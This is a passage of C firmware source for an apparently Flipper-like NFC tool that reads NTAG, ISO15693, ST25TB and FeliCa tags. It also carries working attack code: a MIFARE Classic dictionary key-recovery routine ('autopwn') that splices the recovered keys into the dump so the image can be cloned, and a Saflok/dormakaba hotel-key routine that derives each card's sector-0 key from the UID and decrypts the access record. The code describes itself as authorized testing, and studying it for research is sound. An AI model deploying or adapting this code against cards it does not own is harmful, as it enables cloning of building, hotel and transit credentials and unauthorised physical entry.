        case 0x10: case 0x11:            snprintf(in->model, sizeof in->model, "MIFARE Plus \xC2\xB7 SL2"); in->block_size = 0; /* T9 */
                                         in->plus_present = true; in->plus_sl = 2;                     break;
        default:                         snprintf(in->model, sizeof in->model, "MIFARE Classic (SAK 0x%02X)", sak);                                  break;
    }
}

/* T2T (NTAG / Ultralight) page dump via rfalT2TPollerRead (16 B = 4 pages per call). Reads pages
 * [startPage, endPage) and APPENDS to s_dump, continuing from whatever is already there — so the caller
 * can read the mandatory first pages BEFORE a best-effort GET_VERSION (which halts a plain Ultralight)
 * and then extend once GET_VERSION reports the real geometry. Stops at the first READ that NAKs/times
 * out, which is the normal end-of-memory / locked-page signal. */
static void t2t_dump_range(nocsif_nfc_info_t *in, uint16_t startPage, uint16_t endPage)
{
    uint16_t pos = (uint16_t)s_dump_len;
    for (uint16_t p = startPage; p < endPage && pos < s_dump_cap; p += 4) {
        uint8_t  rx[16];
        uint16_t rcv = 0;
        if (s_nfc->rfalT2TPollerRead((uint8_t)p, rx, sizeof rx, &rcv) != ERR_NONE || rcv < 4) { break; }
        uint16_t n = (rcv > 16) ? 16 : rcv;
        if (pos + n > s_dump_cap) { n = (uint16_t)(s_dump_cap - pos); }
        memcpy(s_dump + pos, rx, n);
        pos += n;
        in->read_blocks = (uint16_t)(pos / 4);
    }
    s_dump_len = pos;
    /* Writable hint from the static lock bytes (page 2, bytes 2-3): all-zero => unlocked. Set once. */
    if (pos >= 12 && in->writable < 0) { in->writable = (s_dump[10] == 0 && s_dump[11] == 0) ? 1 : 0; }
}

/* NFC-V (ISO15693) block dump via ReadSingleBlock until the tag stops answering. */
static void nfcv_dump(const rfalNfcDevice *dev, nocsif_nfc_info_t *in)
{
    const uint8_t *uid = dev->nfcid;          /* RFAL points nfcid at the NFC-V UID */
    uint16_t pos = 0, blk = 0;
    uint8_t  bs = 0;
    for (blk = 0; blk < 256 && pos < s_dump_cap; blk++) {
        uint8_t  rx[32];
        uint16_t rcv = 0;
        if (s_nfc->rfalNfcvPollerReadSingleBlock(0x02, uid, (uint8_t)blk, rx, sizeof rx, &rcv) != ERR_NONE || rcv < 2) { break; }
        uint8_t dlen = (uint8_t)(rcv - 1);    /* drop the leading status/flag byte */
        if (bs == 0) { bs = dlen; }
        if (pos + dlen > s_dump_cap) { dlen = (uint8_t)(s_dump_cap - pos); }
        memcpy(s_dump + pos, rx + 1, dlen);
        pos += dlen;
    }
    in->block_size  = bs;
    in->block_count = (uint16_t)blk;
    in->read_blocks = (uint16_t)blk;
    in->mem_bytes   = (uint32_t)blk * bs;
    s_dump_len      = pos;
}

/* ====================================================================================
 * T15 — ST25TB / SRIx deep read.
 *
 * rfalNfcDiscover already ran the ST25TB collision resolution (Initiate / pcall16 anticollision +
 * Select + Get_UID), so the chip is Selected when we land here; read its blocks directly and, if the
 * session dropped, re-run Initiate + Select once. Blocks are 4 bytes; addresses are capped at 128
 * because SRIX4K wraps reads above 127 back to (addr mod 128) while the smaller SRI512 / SRI2K chips
 * stop answering past their last block, so a stop-on-error walk to 128 dumps exactly the implemented
 * data space. The system / OTP block lives at address 0xFF (count-down / lock bits, read separately).
 * ==================================================================================== */
static void st25tb_dump(const rfalNfcDevice *dev, nocsif_nfc_info_t *in)
{
    in->st25tb_chip_id = dev->dev.st25tb.chipID;   /* Chip_ID from discovery's Select */
    s_nfc->rfalSt25tbPollerInitialize();

    rfalSt25tbBlock blk;
    bool ok0 = (s_nfc->rfalSt25tbPollerReadBlock(0x00, &blk) == ERR_NONE);
    if (!ok0) {
        uint8_t chipId = 0;
        if (s_nfc->rfalSt25tbPollerInitiate(&chipId) == ERR_NONE) {
            in->st25tb_chip_id = chipId;
            s_nfc->rfalSt25tbPollerSelect(chipId);
            ok0 = (s_nfc->rfalSt25tbPollerReadBlock(0x00, &blk) == ERR_NONE);
        }
    }
    if (!ok0) { return; }   /* identify-only; the card keeps its ST25TB labels + UID */

    /* Canonical Get_UID for the saved image (discovery already captured the same 8 bytes). */
    rfalSt25tbUID uid;
    if (s_nfc->rfalSt25tbPollerGetUID(&uid) == ERR_NONE) {
        memcpy(in->uid, uid, RFAL_ST25TB_UID_LEN);
        in->uid_len = RFAL_ST25TB_UID_LEN;
    }

    uint16_t pos = 0, nb = 0;
    if (pos + RFAL_ST25TB_BLOCK_LEN <= s_dump_cap) {           /* block 0 (already read above) */
        memcpy(s_dump + pos, blk, RFAL_ST25TB_BLOCK_LEN); pos += RFAL_ST25TB_BLOCK_LEN; nb = 1;
    }
    for (uint16_t b = 1; b < 128 && pos + RFAL_ST25TB_BLOCK_LEN <= s_dump_cap; b++) {
        if (s_nfc->rfalSt25tbPollerReadBlock((uint8_t)b, &blk) != ERR_NONE) { break; }
        memcpy(s_dump + pos, blk, RFAL_ST25TB_BLOCK_LEN); pos += RFAL_ST25TB_BLOCK_LEN; nb++;
    }
    s_dump_len      = pos;
    in->block_size  = RFAL_ST25TB_BLOCK_LEN;
    in->block_count = nb;
    in->read_blocks = nb;
    in->mem_bytes   = (uint32_t)nb * RFAL_ST25TB_BLOCK_LEN;

    if (s_nfc->rfalSt25tbPollerReadBlock(0xFF, &blk) == ERR_NONE) {   /* system / OTP block */
        memcpy(in->st25tb_system, blk, RFAL_ST25TB_BLOCK_LEN);
        in->st25tb_sys_valid = true;
    }

    /* Refine the model from the measured geometry (chip-exact naming needs the sub-family product
     * code; the data-block count maps cleanly and honestly to the ST25TB size class). */
    const char *geo = (nb >= 128) ? "ST25TB04K / SRIX4K class" :
                      (nb >= 64)  ? "ST25TB02K / SRI2K class"  :
                      (nb >= 16)  ? "ST25TB512 / SRI512 class" :
                                    "ST25TB / SRIx";
    snprintf(in->model, sizeof in->model, "%s", geo);
}

/* ====================================================================================
 * T5 — FeliCa / NFC-F deep read.
 *
 * Re-affirm the IDm via a system-code poll, capture the primary system code + PMm, probe a bounded
 * set of well-known system codes, then dump an open (no-encryption) service block-by-block. Uses only
 * the high-level RFAL FeliCa wrappers (poll / check) so framing + CRC are handled exactly as the
 * in-repo NDEF-T3T path does. A FeliCa card is connectionless (every command is IDm-addressed), so no
 * activation state is needed beyond putting the poller in NFC-F mode. Blocks are 16 bytes.
 * ==================================================================================== */
static const uint16_t FELICA_SYS_CODES[] = {
    0x0003,   /* transit common area (stored-fare, Suica-style)          */
    0x8008,   /* transit variant                                          */
    0x12FC,   /* NFC Forum NDEF (Type-3 Tag)                              */
    0xFE00,   /* common / vendor area                                     */
};
static const uint16_t FELICA_SVC_CODES[] = {
    0x090F,   /* transit stored-fare log — read without encryption        */
    0x000B,   /* NFC Forum NDEF service — read-only                       */
    0x0009,   /* NFC Forum NDEF service — read / write                    */
    0x004B,   /* common read without encryption                           */
};

static void felica_dump(const rfalNfcDevice *dev, nocsif_nfc_info_t *in)
{
    if (s_nfc->rfalNfcfPollerInitialize(RFAL_BR_212) != ERR_NONE) { return; }

    const uint8_t    *idm = dev->nfcid;   /* 8-byte IDm (== NFCID2), captured at activation */
    rfalFeliCaPollRes pollRes[1];
    uint8_t           devCnt = 0, coll = 0;

    /* Poll with the System-Code request (RC=01): the primary system code is the response's own last
     * two bytes (RD), located off the frame LEN byte so the layout can't drift. */
    if (s_nfc->rfalNfcfPollerPoll(RFAL_FELICA_1_SLOT, 0xFFFF, (uint8_t)RFAL_FELICA_POLL_RC_SYSTEM_CODE,
                                  pollRes, &devCnt, &coll) == ERR_NONE && devCnt >= 1) {
        const uint8_t *r   = pollRes[0];
        uint8_t        len = r[0];                       /* bytes following the LEN byte */
        if (len >= 18U && (uint16_t)len < sizeof(rfalFeliCaPollRes)) {
            in->felica_syscode = (uint16_t)(((uint16_t)r[len - 1] << 8) | r[len]);   /* RD */
        }
    }

    /* PMm (IC manufacturer parameters): the 8 bytes after the IDm on a plain presence poll. */
    if (s_nfc->rfalNfcfPollerPoll(RFAL_FELICA_1_SLOT, 0xFFFF, (uint8_t)RFAL_FELICA_POLL_RC_NO_REQUEST,
                                  pollRes, &devCnt, &coll) == ERR_NONE && devCnt >= 1) {
        memcpy(in->felica_pmm, &pollRes[0][10], 8);
    }

    /* System-code enumeration: the primary plus a bounded probe of well-known codes (each that answers
     * a 1-slot poll is present). A raw Request-System-Code frame would list every system; this
     * wrapper-only probe covers the common transit / NDEF systems without a hand-built frame. */
    if (in->felica_syscode != 0 && in->felica_sys_count < 4) {
        in->felica_systems[in->felica_sys_count++] = in->felica_syscode;
    }
    for (size_t i = 0; i < (sizeof FELICA_SYS_CODES / sizeof FELICA_SYS_CODES[0]) &&
                       in->felica_sys_count < 4; i++) {
        uint16_t cand = FELICA_SYS_CODES[i];
        if (cand == in->felica_syscode) { continue; }
        uint8_t dc = 0, cl = 0;
        if (s_nfc->rfalNfcfPollerPoll(RFAL_FELICA_1_SLOT, cand, (uint8_t)RFAL_FELICA_POLL_RC_NO_REQUEST,
                                      pollRes, &dc, &cl) == ERR_NONE && dc >= 1) {
            in->felica_systems[in->felica_sys_count++] = cand;
        }
    }

    /* Open-service block read: try each candidate read-without-encryption service until one returns
     * block 0, then walk it into the dump (16 B each). Open services need no authentication, so this
     * reads their stored-fare / NDEF blocks straight off the card. */
    uint16_t pos = 0, nb = 0, used_svc = 0;
    for (size_t s = 0; s < (sizeof FELICA_SVC_CODES / sizeof FELICA_SVC_CODES[0]) && used_svc == 0; s++) {
        rfalNfcfServ               serv = (rfalNfcfServ)FELICA_SVC_CODES[s];
        rfalNfcfBlockListElem      ble  = { 0x80, 0 };   /* 2-byte element (bit7=1), 1-byte block num */
        rfalNfcfServBlockListParam sb   = { 1, &serv, 1, &ble };
        uint8_t  rx[40];
        uint16_t rcv = 0;
        if (s_nfc->rfalNfcfPollerCheck(idm, &sb, rx, sizeof rx, &rcv) == ERR_NONE && rcv >= 17U) {
            used_svc = FELICA_SVC_CODES[s];
            if (pos + 16 <= s_dump_cap) { memcpy(s_dump + pos, rx + 1, 16); pos += 16; nb++; }
        }
    }
    if (used_svc != 0) {
        in->felica_service = used_svc;
        rfalNfcfServ serv = (rfalNfcfServ)used_svc;
        for (uint16_t b = nb; b < 64 && pos + 16 <= s_dump_cap; b++) {
            rfalNfcfBlockListElem      ble = { 0x80, b };
            rfalNfcfServBlockListParam sb  = { 1, &serv, 1, &ble };
            uint8_t  rx[40];
            uint16_t rcv = 0;
            if (s_nfc->rfalNfcfPollerCheck(idm, &sb, rx, sizeof rx, &rcv) != ERR_NONE || rcv < 17U) { break; }
            memcpy(s_dump + pos, rx + 1, 16); pos += 16; nb++;
        }
    }
    s_dump_len = pos;
    if (nb > 0) {
        in->block_size  = (uint8_t)RFAL_NFCF_BLOCK_LEN;   /* 16 */
        in->block_count = nb;
        in->read_blocks = nb;
        in->mem_bytes   = (uint32_t)nb * RFAL_NFCF_BLOCK_LEN;
    }

    const char *sysname = (in->felica_syscode == 0x0003) ? "FeliCa \xC2\xB7 transit (stored fare)" :
                          (in->felica_syscode == 0x12FC) ? "FeliCa \xC2\xB7 NDEF (Type 3)"         :
                                                           "FeliCa / NFC-F";
    snprintf(in->model, sizeof in->model, "%s", sysname);
}

/* ====================================================================================
 * T7 — MIFARE Classic dictionary dump (CRYPTO1 via rfal_mf1).
 *
 * rfal_mf1's authenticate() issues a *plaintext* first-auth, so it only succeeds against a card in
 * the fresh ACTIVE (pre-crypto) state — and a FAILED CRYPTO1 auth mutes the card. Both mean every
 * auth attempt must be preceded by a re-select (WUPA -> anticoll -> SELECT), which the low-level
 * NFC-A poller does while the field stays on. So the attack is: for each sector, re-select + try
 * each dictionary key as Key A then Key B until one authenticates, then read that sector's blocks.
 * The recovered keys are spliced back into each sector trailer so the saved image is clone-grade.
 * 4-byte NFCID1 only (rfal_mf1 auth derives the session from a 32-bit UID). Bounded: ~sectors x keys
 * re-selects, so the built-in dictionary is kept short to hold the SD lock for only a few seconds.
 * ==================================================================================== */

/* The key dictionary itself (built-in standard + extended sets, the operator custom list, the active
 * mode) lives in keydict.c (TL6) and is queried through nocsif_keydict_count() / _get(). Those are pure
 * RAM + flash-`const` reads — no flash/SPI/SD — so they are safe on this worker. The manager UI (NFC
 * Tools > Key Dictionary, and NFC Settings) edits + persists it; here we only iterate the active set.
 *
 * KEPT BOUNDED on purpose: the dump is a synchronous per-sector attack that holds the SD/SPI3 lock, and
 * every un-crackable sector costs ~2 x (dictionary size) field re-selects (~45 ms each). keydict caps
 * the active set well under the task-WDT, and classic_dump adds a wall-time budget on top; a giant
 * multi-thousand-key list is a future chunked/async loader, not this synchronous path. */

/* Bring the activated NFC-A card back to the fresh ACTIVE (pre-crypto) state so the next plaintext
 * auth can run. Field stays on; this is WUPA + SELECT on the same UID. */
static bool nfca_reselect(const rfalNfcDevice *dev)
{
    rfalNfcaSensRes sens;
    if (s_nfc->rfalNfcaPollerCheckPresence(RFAL_14443A_SHORTFRAME_CMD_WUPA, &sens) != ERR_NONE) {
        return false;
    }
    rfalNfcaSelRes sel;
    return s_nfc->rfalNfcaPollerSelect(dev->nfcid, dev->nfcidLen, &sel) == ERR_NONE;
}

/* Power-cycle the RF field, then WUPA + SELECT. A plain WUPA (nfca_reselect) wakes a HALTed card but
 * CANNOT recover a card left in the CRYPTO1-authenticated state after a *successful* sector auth — only
 * a field reset (or an encrypted HALT) does. Without this, every sector boundary carried the previous
 * sector's crypto session forward and the reselect silently failed, so only every OTHER sector dumped.
 * Used at each sector boundary and at the first key of each dictionary search; the cheap WUPA-only
 * nfca_reselect still handles the wrong-key HALTs inside a search. */
static bool nfca_fresh_select(const rfalNfcDevice *dev)
{
    if (s_reader == NULL) { return false; }
    s_reader->rfalFieldOff();
    vTaskDelay(pdMS_TO_TICKS(6));                   /* >= t_field_off so the card fully powers down */
    if (s_reader->rfalFieldOnAndStartGT() != ERR_NONE) { return false; }
    return nfca_reselect(dev);                      /* card is now IDLE — WUPA + SELECT */
}

/* Dictionary-tier + safety-backstop controls for the dump, set by classic_dump / classic_autopwn.
 *  - s_dump_big_tier: when set, a full_scan search draws from the BIG tier (custom+std+ext+KD_BIG,
 *    ~2525 keys) instead of the small scan set (~50). Only the EXPLICIT autopwn/"Recover keys" action
 *    turns this on; the per-tap auto read leaves it false, so a tap never runs thousands of keys.
 *  - s_dump_backstop_us: #6 — NOT a functional cap. The old hard 30/60 s walls are gone; the dump now
 *    releases the SD/SPI3 lock + feeds the WDT between sectors (cooperative), so a long recovery no
 *    longer starves SD or trips the task-watchdog and runs to completion with a progress bar. This is
 *    only a last-resort guard against a wedged card (an auth that somehow never advances): generous on
 *    the explicit path (minutes), tighter on the opportunistic per-tap read so a tap stays snappy. It
 *    is checked INSIDE the key loop too, so a single fully-diversified sector can't spin past it.
 *    0 = disarmed (the nested/anchor callers that pass full_scan=false run with no backstop).
 *  - s_dump_keys_tried: running count of dictionary auth attempts this dump, mirrored into
 *    s_autopwn.keys_tried for the live "keys tried" readout on the Key Recovery panel. */
static bool     s_dump_big_tier    = false;
static int64_t  s_dump_backstop_us = 0;
static uint32_t s_dump_keys_tried  = 0;
static bool     s_dump_tap_escalate  = false; /* set only during the per-tap big-dict gap-fill (auto-escalate) */
static uint64_t s_dump_recovered_mask = 0;    /* bit per sector opened this read; the tap gap-fill skips set bits */

/* Try one key against a block, re-selecting first. `attempt==0` power-cycles the field (the card may
 * still be CRYPTO1-authenticated from the previous sector/search, which a plain WUPA cannot clear);
 * later attempts only recover from the HALT a wrong-key auth leaves, which the cheap WUPA handles.
 * Returns ERR_NONE on auth, ERR_IO on a select failure (card gone), else the auth error. */
static ReturnCode classic_try_key(const rfalNfcDevice *selDev, const rfalNfcDevice *authDev,
                                  uint8_t blockNo, uint8_t authCmd, const uint8_t *key, size_t attempt)
{
    bool sel = (attempt == 0) ? nfca_fresh_select(selDev) : nfca_reselect(selDev);
    if (!sel) { return ERR_IO; }                        /* card gone / bus fault — stop the search */
    s_dump_keys_tried++;                                /* #6 live progress — one dictionary auth attempt */
    rfalMf1CryptoState st;
    return s_mf1->authenticate(&st, authDev, blockNo, key, authCmd);
}

/* Find the key that opens one block for one auth command. On success copies the 6-byte key into
 * out[] and returns true; false if no key in the active set opens it (or the card dropped off the bus).
 * Tries the caller's priority list first — the keys already recovered from earlier sectors, since most
 * cards reuse a handful of keys across the card — then the active key dictionary (keydict.c: custom +
 * the std/extended base per the TL6 mode), skipping any priority key to avoid re-trying. Re-selects
 * before every attempt (a failed CRYPTO1 auth mutes the card). Yields to the idle task periodically so
 * a large dictionary can't starve the WDT. `out` may be NULL when the caller only needs the yes/no. */
/* `full_scan` = dictionary-on-read: iterate the WHOLE built-in dictionary (custom + std + ext),
 * regardless of the user's keydict mode, so an auto Classic read matches Flipper's broad dict-on-read
 * (OFF still tries nothing). false keeps the active-mode set, for the explicit recovery operations. */
static bool classic_find_key(const rfalNfcDevice *selDev, const rfalNfcDevice *authDev,
                             uint8_t blockNo, uint8_t authCmd,
                             const uint8_t (*prio)[RFAL_MF1_KEY_LEN], size_t nPrio,
                             uint8_t out[RFAL_MF1_KEY_LEN], bool full_scan)
{
    size_t attempt = 0;

    for (size_t pi = 0; pi < nPrio; pi++) {
        ReturnCode r = classic_try_key(selDev, authDev, blockNo, authCmd, prio[pi], attempt++);
        if (r == ERR_IO)   { return false; }
        if (r == ERR_NONE) { if (out) { memcpy(out, prio[pi], RFAL_MF1_KEY_LEN); } return true; }
    }
    bool big   = full_scan && (s_dump_big_tier || s_dump_tap_escalate);
    int  ndict = big       ? nocsif_keydict_scan_big_count()
               : full_scan ? nocsif_keydict_scan_count()
                           : nocsif_keydict_count();
    for (int ki = 0; ki < ndict; ki++) {
        if (s_dump_backstop_us != 0 && esp_timer_get_time() > s_dump_backstop_us) { return false; }
        uint8_t key[RFAL_MF1_KEY_LEN];
        if (!(big       ? nocsif_keydict_scan_big_get(ki, key)
            : full_scan ? nocsif_keydict_scan_get(ki, key)
                        : nocsif_keydict_get(ki, key))) { continue; }
        bool already = false;                           /* already tried as a priority key? */
        for (size_t pi = 0; pi < nPrio; pi++) {
            if (memcmp(prio[pi], key, RFAL_MF1_KEY_LEN) == 0) { already = true; break; }
        }
        if (already) { continue; }
        if ((attempt & 0x1FU) == 0x1FU) {
            vTaskDelay(1);                               /* feed the idle task every ~32 attempts (WDT)  */
            if (s_dump_big_tier) { s_autopwn.keys_tried = s_dump_keys_tried; }  /* #6 live "keys tried" */
        }
        ReturnCode r = classic_try_key(selDev, authDev, blockNo, authCmd, key, attempt++);
        if (r == ERR_IO)   { return false; }
        if (r == ERR_NONE) { if (out) { memcpy(out, key, RFAL_MF1_KEY_LEN); } return true; }
    }
    return false;
}

/* Dictionary-dump an activated MIFARE Classic into s_dump (block N at s_dump[N*16]). Fills in the
 * mf_sectors_* counters + writable hint and returns the sector count recovered. */
static int classic_dump(const rfalNfcDevice *dev, nocsif_nfc_info_t *in, bool escalate_fill = false)
{
    s_dump_backstop_us = 0;                 /* cleared until armed below (early-return safe)             */
    s_dump_keys_tried  = 0;                 /* #6 reset the live "keys tried" counter for this dump      */
    if (s_mf1 == NULL) { return 0; }
    if (dev->nfcid == NULL || dev->nfcidLen < 4U) {
        publish_readout("MIFARE Classic \xC2\xB7 dictionary dump needs a UID.");
        return 0;
    }
    /* CRYPTO1 keys its keystream with 4 UID bytes. A 4-byte-UID Classic uses the whole UID; a 7- or
     * 10-byte-UID Classic (including UID-changeable "magic" 4K cards) authenticates with the LAST 4
     * bytes (NXP cascade rule). SELECT still needs the full UID for anticollision, so split the device:
     * selDev = dev (full, for WUPA+SELECT), authDev = a copy whose nfcid points at the last 4 bytes. */
    rfalNfcDevice authDev = *dev;
    authDev.nfcid    = dev->nfcid + (dev->nfcidLen - 4U);
    authDev.nfcidLen = 4U;

    /* Put the NFC-A poller back into poll mode so the per-sector WUPA + SELECT re-selects work (the
     * card was brought up through the high-level discovery state machine). */
    s_nfc->rfalNfcaPollerInitialize();

    uint8_t numSectors = (in->mem_bytes >= 4096) ? 40 :
                         (in->mem_bytes <= 320)  ? 5  : 16;
    in->mf_sectors_total = numSectors;

    uint16_t totalBytes = (uint16_t)in->mem_bytes;
    if (totalBytes == 0 || totalBytes > s_dump_cap) { totalBytes = (uint16_t)s_dump_cap; }
    if (!escalate_fill) {
        memset(s_dump, 0, totalBytes);                  /* unrecovered blocks stay 0 in the image */
        s_dump_recovered_mask = 0;                      /* fresh sweep — no sector opened yet       */
    }
    s_dump_len = totalBytes;

    /* Keys recovered so far — tried first on later sectors (most cards reuse a few keys card-wide),
     * which turns a full dictionary rescan into a 1-2 attempt hit. 80 = worst case of a unique A+B per
     * 4K sector. Stack cost ~480 B on the 6144 B internal worker stack. */
    uint8_t seen[80][RFAL_MF1_KEY_LEN];
    size_t  nSeen = 0;

    /* #6 — the old hard 30/60 s functional walls are gone: the explicit recovery now runs to completion
     * with a progress bar. Two mechanisms replace them, so completion no longer starves SD or trips the
     * task-watchdog:
     *   (a) cooperative lock release — between sectors we drop the shared SD/SPI3 lock + vTaskDelay so a
     *       pending SD transfer gets the bus (no more "/sd lock held N ms by nfc"), then re-take it (the
     *       next sector re-selects with a full field power-cycle, so the dropped inter-sector session is
     *       harmless). This mirrors scan_loop's per-cycle release and the field-meter loop's pattern.
     *   (b) s_dump_backstop_us — NOT a functional cap: a generous last-resort guard against a wedged card
     *       (minutes on the explicit big-tier path; the per-tap opportunistic read keeps a tight bound so
     *       a tap stays snappy). Checked at each sector boundary AND inside classic_find_key. */
    const int64_t DUMP_BACKSTOP_US = escalate_fill  ? 60000000  :             /* 60 s one-time tap gap-fill dig */
                                     s_dump_big_tier ? 600000000 : 25000000;  /* 10 min guard / 25 s tap        */
    int64_t t_start = esp_timer_get_time();
    s_dump_backstop_us  = t_start + DUMP_BACKSTOP_US;
    s_dump_tap_escalate = escalate_fill;               /* classic_find_key draws the big tier while set */
    bool    hit_backstop = false;
    if (s_dump_big_tier) {                              /* #6 arm the live progress panel for this run   */
        s_autopwn.sectors_total   = numSectors;
        s_autopwn.sectors_scanned = 0;
        s_autopwn.keys_tried      = 0;
    }

    int recovered  = escalate_fill ? (int)in->mf_sectors_found : 0;  /* gap-fill adds to the fast-pass tally */
    int blocksRead = escalate_fill ? (int)in->read_blocks      : 0;
    for (uint8_t sec = 0; sec < numSectors; sec++) {
        /* tap gap-fill: this sector was already opened by the fast pass (or saflok) — keep its image. */
        if (escalate_fill && (s_dump_recovered_mask & (1ULL << sec))) { continue; }
        /* #6 cooperative yield between sectors: release the SD lock so other tasks' SD I/O can run, feed
         * the WDT, and publish live progress. Skipped before the first sector (we hold the lock fresh). */
        if (sec > 0) {
            if (s_dump_big_tier) {
                s_autopwn.sectors_scanned = sec;
                s_autopwn.sectors_found   = (uint8_t)recovered;
                s_autopwn.keys_tried      = s_dump_keys_tried;
            }
            nocsif_sdcard_unlock();
            vTaskDelay(pdMS_TO_TICKS(2));               /* a context switch so a waiter grabs the bus     */
            while (!nocsif_sdcard_lock(1000)) { /* the caller expects the lock held on return */ }
        }
        int16_t first = RfalMf1Class::sectorFirstBlock(sec);
        uint8_t cnt   = RfalMf1Class::sectorBlockCount(sec);
        if (first < 0 || cnt == 0) { continue; }
        if (esp_timer_get_time() - t_start > DUMP_BACKSTOP_US) { hit_backstop = true; break; }

        uint8_t kA[RFAL_MF1_KEY_LEN], kB[RFAL_MF1_KEY_LEN];
        bool haveA = classic_find_key(dev, &authDev, (uint8_t)first, RFAL_MF1_AUTH_KEY_A, seen, nSeen, kA, true);
        /* Tap gap-fill: once key A opens the sector, do NOT burn a full big-dictionary sweep hunting a key B
         * that is usually absent from every dictionary. That fruitless per-sector big sweep (~15 s each) is
         * what pushed a 4K card past the escalation backstop with sectors still locked. A cheap active-set
         * pass (the priority list + custom/STD/EXT) still catches a reused/common key B for the clone image.
         * If key A did NOT open the sector we keep the full sweep — key B may be the only way in. */
        bool bFull = !escalate_fill || !haveA;
        bool haveB = classic_find_key(dev, &authDev, (uint8_t)first, RFAL_MF1_AUTH_KEY_B, seen, nSeen, kB, bFull);
        const uint8_t *useKey = haveA ? kA : (haveB ? kB : NULL);
        uint8_t        useCmd = haveA ? RFAL_MF1_AUTH_KEY_A : RFAL_MF1_AUTH_KEY_B;

        /* Remember both recovered keys (deduped) so the next sector tries them before the dictionary. */
        for (int which = 0; which < 2; which++) {
            const uint8_t *k = which ? (haveB ? kB : NULL) : (haveA ? kA : NULL);
            if (k == NULL) { continue; }
            bool dup = false;
            for (size_t i = 0; i < nSeen; i++) { if (memcmp(seen[i], k, RFAL_MF1_KEY_LEN) == 0) { dup = true; break; } }
            if (!dup && nSeen < (sizeof seen / RFAL_MF1_KEY_LEN)) { memcpy(seen[nSeen++], k, RFAL_MF1_KEY_LEN); }
        }

        if (useKey == NULL) { continue; }               /* sector not recovered */
        recovered++;
        s_dump_recovered_mask |= (1ULL << sec);          /* mark opened — the tap gap-fill skips it */

        /* Fresh auth for a clean crypto session, then read the whole sector. The keyB search above may
         * have left the card authenticated, so power-cycle the field (not just WUPA) before re-selecting. */
        if (!nfca_fresh_select(dev)) { continue; }
        rfalMf1CryptoState st;
        if (s_mf1->authenticate(&st, &authDev, (uint8_t)first, useKey, useCmd) != ERR_NONE) { continue; }
        for (uint8_t b = 0; b < cnt; b++) {
            uint8_t blk = (uint8_t)(first + b);
            uint8_t data[RFAL_MF1_BLOCK_LEN];
            if (s_mf1->readBlock(&st, blk, data) == ERR_NONE) {
                memcpy(s_dump + (uint16_t)blk * RFAL_MF1_BLOCK_LEN, data, RFAL_MF1_BLOCK_LEN);
                blocksRead++;
            }
        }
        /* Splice the recovered keys into the sector trailer (Key A = [0..5], Key B = [10..15]); on a
         * live read Key A reads back as zero, so this makes the saved image a complete clone source. */
        uint16_t toff = (uint16_t)(first + cnt - 1) * RFAL_MF1_BLOCK_LEN;
        if (haveA && toff + 6  <= totalBytes) { memcpy(s_dump + toff,      kA, 6); }
        if (haveB && toff + 16 <= totalBytes) { memcpy(s_dump + toff + 10, kB, 6); }

        /* K2 — stage the recovered sector keys for the post-unlock auto-fold (dictionary + record). */
        if (haveA) { nfc_key_stage(sec, NOCSIF_NFC_KEY_SLOT_A, kA); }
        if (haveB) { nfc_key_stage(sec, NOCSIF_NFC_KEY_SLOT_B, kB); }

        ESP_LOGW(TAG, "  sector %2u: key %s = %02X%02X%02X%02X%02X%02X",
                 sec, haveA ? "A" : "B", useKey[0], useKey[1], useKey[2], useKey[3], useKey[4], useKey[5]);
    }
    if (hit_backstop) {
        ESP_LOGW(TAG, "  dump hit the %d s safety backstop (wedged card?) — partial recovery",
                 (int)(DUMP_BACKSTOP_US / 1000000));
    }
    if (s_dump_big_tier) {                              /* #6 final progress snapshot (bar reaches 100%) */
        s_autopwn.sectors_scanned = numSectors;
        s_autopwn.sectors_found   = (uint8_t)recovered;
        s_autopwn.keys_tried      = s_dump_keys_tried;
    }

    s_dump_backstop_us  = 0;                            /* disarm for the explicit (non-dump) callers    */
    s_dump_tap_escalate = false;
    in->mf_sectors_found = (uint8_t)recovered;
    in->read_blocks      = (uint16_t)blocksRead;
    in->block_count      = (uint16_t)(totalBytes / RFAL_MF1_BLOCK_LEN);
    if (recovered > 0) { in->writable = 1; }            /* an authenticated sector is read/writable */
    return recovered;
}

/* T4/#4 — Saflok / dormakaba MIFARE Classic 1K decode. A Saflok 1K diversifies its sector-0 Key A per
 * card (UID -> KDF), so the generic dictionary dump above never opens sector 0 (where the encrypted
 * "basic access" record lives), even though the fixed sector-1 key 2A2C13CC242A is a dictionary hit.
 * Here we derive that per-card key, authenticate sector 0, read the record (block 1 + block 2 byte 0),
 * splice it into the dump image, and decrypt it. Field extraction happens at render time (ui.c) from
 * the stored 17-byte decoded record. Pure detection + read; the decoder (saflok.c) is self-contained.
 * Owner's own hotel keys, authorized testing. Runs only for a 4-byte-UID Classic 1K. */
static void saflok_try(const rfalNfcDevice *dev, nocsif_nfc_info_t *in)
{
    if (s_mf1 == NULL || dev->nfcid == NULL) { return; }
    if (dev->nfcidLen != NOCSIF_SAFLOK_UID_LEN) { return; }   /* Saflok uses 4-byte-UID 1K cards     */
    if (in->mem_bytes != 1024) { return; }                    /* 1K geometry only (per the plugin)   */

    uint8_t kdf[NOCSIF_SAFLOK_KEY_LEN];
    nocsif_saflok_key(dev->nfcid, kdf);                       /* UID -> sector-0 Key A               */

    rfalNfcDevice authDev = *dev;                             /* 4-byte UID: auth uses the whole UID */

    /* Authenticate sector 0 (block 0) with the derived key. Success both DETECTS Saflok (the key is
     * card-specific) and opens the sector that holds the record. */
    if (!nfca_fresh_select(dev)) { return; }
    rfalMf1CryptoState st;
    if (s_mf1->authenticate(&st, &authDev, 0, kdf, RFAL_MF1_AUTH_KEY_A) != ERR_NONE) {
        return;                                               /* sector-0 KDF auth failed -> not Saflok */
    }

    uint8_t blk1[RFAL_MF1_BLOCK_LEN], blk2[RFAL_MF1_BLOCK_LEN];
    if (s_mf1->readBlock(&st, 1, blk1) != ERR_NONE) { return; }
    if (s_mf1->readBlock(&st, 2, blk2) != ERR_NONE) { return; }

    uint8_t basic[NOCSIF_SAFLOK_BA_LEN];
    memcpy(basic, blk1, 16);
    basic[16] = blk2[0];

    /* Splice sector 0 (blocks 1,2) + the derived Key A into the dump image for a complete clone source. */
    if (s_dump && s_dump_cap >= 64) {
        memcpy(s_dump + 1 * RFAL_MF1_BLOCK_LEN, blk1, RFAL_MF1_BLOCK_LEN);
        memcpy(s_dump + 2 * RFAL_MF1_BLOCK_LEN, blk2, RFAL_MF1_BLOCK_LEN);
        memcpy(s_dump + 3 * RFAL_MF1_BLOCK_LEN, kdf, NOCSIF_SAFLOK_KEY_LEN);   /* sector-0 trailer Key A */
        if (s_dump_len < 64) { s_dump_len = 64; }
    }
